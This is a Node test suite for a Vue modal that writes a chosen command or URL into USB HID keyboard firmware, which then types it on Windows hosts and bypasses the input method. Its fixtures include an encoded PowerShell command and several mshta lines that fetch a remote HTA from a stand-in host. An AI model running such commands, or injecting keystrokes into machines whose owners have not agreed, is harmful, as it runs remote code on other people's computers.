const { test, afterEach } = require('node:test')
const assert = require('node:assert/strict')
const fs = require('node:fs')
const path = require('node:path')
require('../helpers/vue-dom.cjs')
const { mount, flushPromises } = require('@vue/test-utils')
const Antd = require('ant-design-vue')

const Modal = require('../../src/pages/ScriptManagement/FirmwareUpdateModal.vue')
const { patchFirmwareImage } = require('../../src/utils/hidFirmwareImage.mjs')
const manifestText = fs.readFileSync(path.resolve(__dirname, '../../public/firmware/hid-keyboard/manifest.json'), 'utf8')
const image = fs.readFileSync(path.resolve(__dirname, '../../public/firmware/hid-keyboard/HidKeyboard.bin'))
const manifest = JSON.parse(manifestText)

let wrapper
function restoreBrowser() {
  if (wrapper) {
    wrapper.unmount()
    wrapper = undefined
  }
  Antd.Modal.destroyAll()
  document.body.replaceChildren()
  delete navigator.hid
  delete navigator.usb
  delete window.isSecureContext
  delete globalThis.fetch
}

function installFirmwareFetch() {
  globalThis.fetch = async (url) => {
    if (String(url).endsWith('/manifest.json')) {
      return { ok: true, async json() { return JSON.parse(manifestText) } }
    }
    if (String(url).includes('/HidKeyboard.bin')) {
      const data = image.buffer.slice(image.byteOffset, image.byteOffset + image.byteLength)
      return { ok: true, async arrayBuffer() { return data.slice(0) } }
    }
    return { ok: false, status: 404 }
  }
}

function installBrowserUsb() {
  window.isSecureContext = true
  Object.defineProperty(navigator, 'hid', { configurable: true, value: {} })
  Object.defineProperty(navigator, 'usb', { configurable: true, value: {} })
}

async function settle() {
  await flushPromises()
  await new Promise(resolve => setTimeout(resolve, 0))
  await flushPromises()
}

async function openModal(scripts) {
  wrapper = mount(Modal, {
    attachTo: document.body,
    props: { open: true, scripts },
    global: { plugins: [Antd] },
  })
  await settle()
}

const scripts = [
  {
    id: 1,
    name: '脚本一',
    ps1: 'powershell -EncodedCommand ZgA=',
    hta: 'mshta https://fixture.example.test/payload.hta',
  },
  {
    id: 2,
    name: '脚本二',
    ps1: '',
    hta: 'mshta https://fixture.example.test/second.hta',
  },
]

afterEach(restoreBrowser)

test('script mode offers both Windows formats and keeps the chosen long command', async () => {
  installBrowserUsb()
  installFirmwareFetch()
  await openModal(scripts)

  assert.equal(document.querySelector('[data-firmware-mode="script"]').getAttribute('aria-checked'), 'true')
  assert.equal(document.querySelector('[data-firmware-format="ps1"]').getAttribute('aria-checked'), 'true')
  assert.match(document.querySelector('[data-firmware-format="ps1"]').textContent, /Windows 8 及以上/)
  assert.match(document.querySelector('[data-firmware-format="hta"]').textContent, /Windows 7/)
  assert.match(document.querySelector('.firmware-command').textContent, /powershell -EncodedCommand ZgA=/)
  assert.equal(document.querySelector('[data-firmware-primary]').disabled, false)
  const imeSelect = document.querySelector('[data-firmware-ime]')
  assert.equal(imeSelect.value, 'altCode')
  assert.match(document.body.textContent, /Alt 码兼容（默认，完全绕过输入法）/)
  assert.match(document.body.textContent, /CapsLock 快速（依赖输入法支持）/)
  imeSelect.value = 'capsLock'
  imeSelect.dispatchEvent(new Event('change', { bubbles: true }))
  await settle()
  assert.equal(document.querySelector('[data-firmware-ime]').value, 'capsLock')

  const select = document.querySelector('#firmware-script-select')
  select.value = '2'
  select.dispatchEvent(new Event('change', { bubbles: true }))
  await settle()
  assert.equal(document.querySelector('[data-firmware-format="hta"]').getAttribute('aria-checked'), 'true')
  assert.equal(document.querySelector('[data-firmware-format="ps1"]').disabled, true)
  assert.match(document.querySelector('.firmware-command').textContent, /second\.hta/)
  assert.equal(document.body.textContent.includes('macOS'), false)
  assert.equal(document.body.textContent.includes('Linux'), false)
})

test('oversized or unavailable long commands explain the limit and disable the primary action', async () => {
  installBrowserUsb()
  installFirmwareFetch()
  await openModal([
    { id: 3, name: '超长脚本', ps1: 'powershell ' + 'a'.repeat(5104), hta: 'mshta https://fixture.example.test/ok.hta' },
  ])
  assert.match(document.querySelector('[role="alert"]').textContent, /超过设备可写入上限/)
  assert.equal(document.querySelector('[data-firmware-primary]').disabled, true)
  assert.equal(document.querySelector('[data-firmware-download]').disabled, true)
})

test('default website mode clears the script requirement and uses the bundled URL', async () => {
  installBrowserUsb()
  installFirmwareFetch()
  await openModal([])
  assert.equal(document.querySelector('[data-firmware-mode="url"]').getAttribute('aria-checked'), 'true')
  assert.match(document.querySelector('.firmware-command').textContent, /https:\/\/tiku\.zelly\.cn/)
  assert.equal(document.querySelector('[data-firmware-primary]').disabled, false)
  assert.equal(document.querySelector('[data-firmware-download]').disabled, false)
  assert.equal(document.querySelector('[data-firmware-ime]').value, 'altCode')
})

test('unsupported browsers show a WebHID/WebUSB explanation instead of enabling the action', async () => {
  installFirmwareFetch()
  await openModal(scripts)
  assert.match(document.body.textContent, /当前浏览器没有 WebHID\/WebUSB|当前浏览器或页面环境/)
  assert.equal(document.querySelector('[data-firmware-primary]').disabled, true)
})

test('the image download works without WebUSB and contains the selected long command', async () => {
  installFirmwareFetch()
  await openModal(scripts)
  document.querySelector('[data-firmware-format="hta"]').click()
  await settle()
  const imeSelect = document.querySelector('[data-firmware-ime]')
  imeSelect.value = 'capsLock'
  imeSelect.dispatchEvent(new Event('change', { bubbles: true }))
  await settle()

  const button = document.querySelector('[data-firmware-download]')
  assert.ok(button)
  assert.equal(button.disabled, false)

  const originalClick = window.HTMLAnchorElement.prototype.click
  const originalCreate = URL.createObjectURL
  const originalRevoke = URL.revokeObjectURL
  let createdBlob
  let clicked
  try {
    window.HTMLAnchorElement.prototype.click = function clickDownload() {
      clicked = { download: this.download, href: this.href }
    }
    URL.createObjectURL = blob => {
      createdBlob = blob
      return 'blob:firmware-download'
    }
    URL.revokeObjectURL = () => {}
    button.click()
    await settle()
  } finally {
    window.HTMLAnchorElement.prototype.click = originalClick
    URL.createObjectURL = originalCreate
    URL.revokeObjectURL = originalRevoke
  }

  assert.deepEqual(clicked, { download: 'HidKeyboard.bin', href: 'blob:firmware-download' })
  const expected = patchFirmwareImage(
    image,
    manifest,
    { action: 'script', format: 'hta', command: scripts[0].hta, imeMode: 'capsLock' },
  )
  assert.equal(expected[manifest.config.address + 7], 1, 'the downloaded image carries the selected input-method mode')
  assert.equal(createdBlob.size, expected.length)
  assert.deepEqual(Buffer.from(await createdBlob.arrayBuffer()), Buffer.from(expected))
})
